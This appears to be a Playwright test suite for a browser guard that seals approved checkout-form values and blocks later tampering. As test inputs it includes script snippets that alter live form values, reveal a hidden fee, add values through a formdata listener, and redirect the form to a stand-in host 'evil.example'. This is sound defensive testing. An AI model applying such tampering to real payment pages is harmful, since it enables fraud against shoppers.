import { expect, type Page, test } from "@playwright/test";
import { type Attack, attacks, trial } from "../tools/race.ts";

for (const attack of Object.keys(attacks) as Attack[]) {
  test(`the guard never sends another payee (${attack})`, async ({ page, baseURL }) => {
    for (let i = 0; i < 5; i++) {
      expect(["NK-2291", null]).toContain(await trial(page, baseURL ?? "", attack, "guard"));
    }
  });
}

type Outcome = { ok: boolean; sent: boolean | string; refused?: string; changes: { what: string }[] };

/** Approves the page after `before` ran, runs `after`, then sends. */
async function send(page: Page, form: string, before = "", after = "") {
  const posts: string[] = [];
  await page.unrouteAll();
  await page.route("**/guarded/**", (route) => {
    if (route.request().method() === "POST") posts.push(route.request().postData() ?? "");
    return route.fulfill({
      contentType: "text/html",
      body: `<!doctype html><meta charset="utf-8"><title>t</title><main><h1>Tea</h1>${form}</main>`,
    });
  });
  await page.goto("/guarded/page");
  const outcome = await page.evaluate(
    async ([before, after]) => {
      const engine = await import(/* @vite-ignore */ `${location.origin}/wasm/aether.js`);
      const guard = await import(/* @vite-ignore */ `${location.origin}/aether-guard.js`);
      await engine.default();
      const run = new Function("form", before ?? "");
      const change = new Function("form", after ?? "");
      const [form] = document.forms;
      run(form);
      const at = Math.floor(Date.now() / 1000);
      const args = [guard.snapshot(), location.href, "buy_now", "{}", true, "07".repeat(32), "01".repeat(16)];
      const seal = JSON.parse(engine.seal_terms(...args, at, at + 60));
      change(form);
      return guard.submit(engine, seal, seal.key);
    },
    [before, after],
  );
  await page.waitForTimeout(100);
  return { ...(outcome as Outcome), posts };
}

const FORM = `<style>.off { display: none }</style><form method="post" action="/guarded/buy"><p>Total £3.00</p>
  <p class="off" id="fee">Fee £9.00</p><textarea name="note"></textarea><input name="qty" type="number" value="1" max="5">
  <select name="size"><option>S<option>M</select><input type="checkbox" name="gift">
  <button name="go" value="1">Buy now</button></form>`;

test("typed values are what is approved and what is sent", async ({ page }) => {
  const typed = `form.note.value = "a\\nb <i>"; form.qty.value = 2; form.size.value = "M"; form.gift.checked = true;`;
  const out = await send(page, FORM, typed);
  expect(out).toMatchObject({ ok: true, sent: true });
  expect(Object.fromEntries(new URLSearchParams(out.posts[0]))).toEqual({
    note: "a\r\nb <i>",
    qty: "2",
    size: "M",
    gift: "on",
    go: "1",
  });
});

test("changes a script makes to live values stop the form", async ({ page }) => {
  for (const [change, what] of [
    ["form.qty.value = 5", "sends qty"],
    ["form.gift.checked = true", "also sends gift"],
    ["form.size.selectedIndex = 1", "sends size"],
    ["document.querySelector('#fee').className = ''", "new: Fee"],
    ["form.action = 'https://evil.example/'", "destination"],
  ] as const) {
    const out = await send(page, FORM, "", change);
    expect(out.changes.map((c) => c.what)).toContain(what);
    expect(out).toMatchObject({ ok: false, sent: false, posts: [] });
  }
});

test("values that only a script adds are noticed", async ({ page }) => {
  const add = "form.addEventListener('formdata', (e) => e.formData.set('qty', '5'))";
  const out = await send(page, FORM, "", add);
  expect(out).toMatchObject({ ok: false, sent: false, posts: [] });
  expect(out.refused).toContain("other values");
});

test("a page that handles its form itself is left to do so", async ({ page }) => {
  const out = await send(page, FORM, "form.addEventListener('submit', (e) => e.preventDefault())");
  expect(out).toMatchObject({ ok: true, sent: "by the page", posts: [] });
});
